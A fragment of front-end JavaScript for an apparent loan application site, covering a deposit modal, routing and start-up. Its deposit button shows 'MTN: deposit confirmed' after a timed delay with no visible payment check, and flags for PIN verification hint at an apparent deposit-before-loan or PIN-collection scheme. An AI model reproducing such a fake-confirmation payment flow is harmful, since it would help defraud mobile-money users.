  tryAgainBtn.addEventListener('click', openDepositModal);
  depositClose.addEventListener('click', closeDepositModal);
  depositCancel.addEventListener('click', closeDepositModal);

  depositConfirm.addEventListener('click', async () => {
    depositConfirm.classList.add('loading');
    depositConfirm.disabled = true;
    await sleep(1800);

    closeDepositModal();

    // Reset the whole application so a fresh run can begin
    $('#formProgress').style.display = '';
    $('#appForm').style.display = '';
    $('#formActions').style.display = '';
    $('#balanceAlert').classList.remove('show');
    authVerified = false;
    pinFlaggedWrong = false;
    [1,2,3,4].forEach(clearStepData);

    // Return to landing
    history.replaceState(null, '', '#/');
    setView('home');
    window.scrollTo({ top: 0, behavior: 'smooth' });
    showToast('MTN: deposit confirmed');

    depositConfirm.classList.remove('loading');
    depositConfirm.disabled = false;
  });

  document.addEventListener('keydown', e => {
    if (e.key === 'Escape' && !depositModal.hidden) closeDepositModal();
  });
})();

/* ============================================================
   ROUTING HANDLERS
   ============================================================ */
function handleRoute(){
  const { view, step } = parseRoute();
  if (view === 'home'){
    setView('home');
  } else {
    setView('apply');
    restorePreviousSteps(step);
    clearStepData(step);
    goToStep(step, { updateHash: false, scroll: false });
    syncAmountChip();
    syncTermChips();
    updateSummary();
  }
}

async function navigateToApply(){
  await showPageLoader();
  history.replaceState(null, '', '#/apply/1');
  setView('apply');
  clearStepData(1);
  goToStep(1, { updateHash: false });
}

$$('[data-nav="apply"]').forEach(el => {
  el.addEventListener('click', e => { e.preventDefault(); navigateToApply(); });
});
$$('[data-nav="home"]').forEach(el => {
  el.addEventListener('click', e => {
    e.preventDefault();
    history.replaceState(null, '', '#/');
    setView('home');
  });
});

$$('[data-scroll]').forEach(el => {
  el.addEventListener('click', e => {
    e.preventDefault();
    const id = el.getAttribute('href');
    setView('home');
    const target = document.querySelector(id);
    if (target) target.scrollIntoView({ behavior: 'smooth' });
  });
});

window.addEventListener('hashchange', handleRoute);

/* ============================================================
   INIT
   ============================================================ */
(function init(){
  bindAutoSave();
  handleRoute();
  syncTermChips();
  syncAmountChip();
  updateSummary();
})();
